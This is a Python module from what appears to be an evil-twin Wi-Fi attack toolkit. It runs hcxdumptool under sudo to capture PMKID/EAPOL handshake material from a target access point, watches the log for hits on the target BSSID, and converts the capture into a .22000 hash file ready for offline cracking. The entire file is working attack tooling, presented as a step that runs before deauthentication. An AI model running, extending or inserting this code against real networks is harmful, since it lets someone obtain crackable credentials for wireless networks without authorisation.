"""Optional PMKID capture step using hcxdumptool.

The orchestrator can run this before deauthentication. It is a pure subprocess
integration: hcxdumptool performs the radio work, while this module only tails
its log and checks the output file.
"""

from __future__ import annotations

import contextlib
import logging
import queue
import re
import threading
import time
from dataclasses import dataclass
from pathlib import Path

from ..config.models import EvilTwinConfig
from ..errors import EvilTwinError
from .process import LogTailer, find_tool, open_log_window, run_tool, spawn_tool, tail_log


@dataclass(frozen=True, slots=True)
class PMKIDResult:
    """Outcome of one PMKID capture attempt."""

    attempted: bool
    captured: bool
    path: Path | None
    message: str


def _looks_like_pmkid_line(line: str, *, bssid: str = "") -> bool:
    """True when a log line reports PMKID/EAPOL material for the target BSSID.

    hcxdumptool can observe material for nearby networks, so when a target
    BSSID is known, reject lines that mention a different (or no matching)
    address.
    """

    lowered = line.lower()
    normalized = lowered.replace(":", "").replace("-", "")
    target = bssid.strip().lower().replace(":", "").replace("-", "")
    has_address = bool(re.search(r"[0-9a-f]{12}", normalized))
    if target and has_address and target not in normalized:
        return False
    if "pmkid" in lowered:
        return True
    return "eapol" in lowered and ("m1" in lowered or "message 1" in lowered)


def capture_pmkid(
    config: EvilTwinConfig,
    *,
    monitor_interface: str,
    session_dir: Path,
    target_bssid: str = "",
    logger: logging.Logger | None = None,
    show_viewer: bool = True,
    stop_event: threading.Event | None = None,
) -> PMKIDResult:
    """Run hcxdumptool for a bounded time and report whether a PMKID arrived."""

    log = logger or logging.getLogger(__name__)
    binary = find_tool(config.hcxdumptool.binary)
    if binary is None:
        return PMKIDResult(
            attempted=False,
            captured=False,
            path=None,
            message=f"{config.hcxdumptool.binary} is not installed",
        )

    output = session_dir / "pmkid.pcapng"
    log_path = session_dir / "pmkid.log"
    log_path.parent.mkdir(parents=True, exist_ok=True)
    log_path.touch(exist_ok=True)

    command = [
        binary,
        "-i",
        monitor_interface,
        "-w",
        str(output),
        *config.hcxdumptool.args,
    ]
    viewer = open_log_window("netaresenal - PMKID capture", log_path) if show_viewer else None
    try:
        process = spawn_tool(command, log_path=log_path, sudo=True)
    except EvilTwinError:
        if viewer is not None:
            viewer.stop()
        raise
    lines: queue.Queue[str] = queue.Queue()
    tailer = LogTailer(log_path, lines.put)
    tailer.start()

    captured = False
    detail = "PMKID capture timed out"
    deadline = time.monotonic() + config.hcxdumptool.timeout_seconds
    try:
        while True:
            if stop_event is not None and stop_event.is_set():
                detail = "PMKID capture cancelled"
                break
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            if not process.is_alive() and lines.empty():
                last = tail_log(log_path, lines=10)
                detail = "hcxdumptool exited before a PMKID was observed"
                if last:
                    detail += f": {last}"
                break
            try:
                line = lines.get(timeout=min(remaining, 0.5))
            except queue.Empty:
                continue
            log.debug("hcxdumptool: %s", line)
            if _looks_like_pmkid_line(line, bssid=target_bssid):
                captured = True
                detail = "PMKID or EAPOL material observed for the target"
                break

        # Some hcxdumptool versions write a 22000 hash file instead of logging
        # the result, so check for a non-empty sibling artifact as well.
        hash_file = output.with_suffix(".22000")
        if not hash_file.exists() and output.exists() and output.stat().st_size > 0:
            convert = find_tool(config.hcxdumptool.convert_binary)
            if convert is not None:
                try:
                    run_tool(
                        [convert, "-o", str(hash_file), str(output)],
                        timeout=120,
                    )
                except EvilTwinError:
                    log.debug("hcxpcapngtool conversion failed", exc_info=True)
        if not captured and hash_file.exists() and hash_file.stat().st_size > 0:
            captured = True
            detail = f"PMKID hash written to {hash_file}"
    finally:
        tailer.stop()
        process.stop()
        if viewer is not None:
            viewer.stop()

    artifact: Path | None = None
    for candidate in (output.with_suffix(".22000"), output):
        if candidate.exists():
            artifact = candidate
            with contextlib.suppress(OSError):
                candidate.chmod(0o600)
            break
    if captured:
        log.info("PMKID capture succeeded: %s", detail)
        return PMKIDResult(True, True, artifact, detail)
    log.info("PMKID capture did not produce material: %s", detail)
    return PMKIDResult(True, False, None, detail)
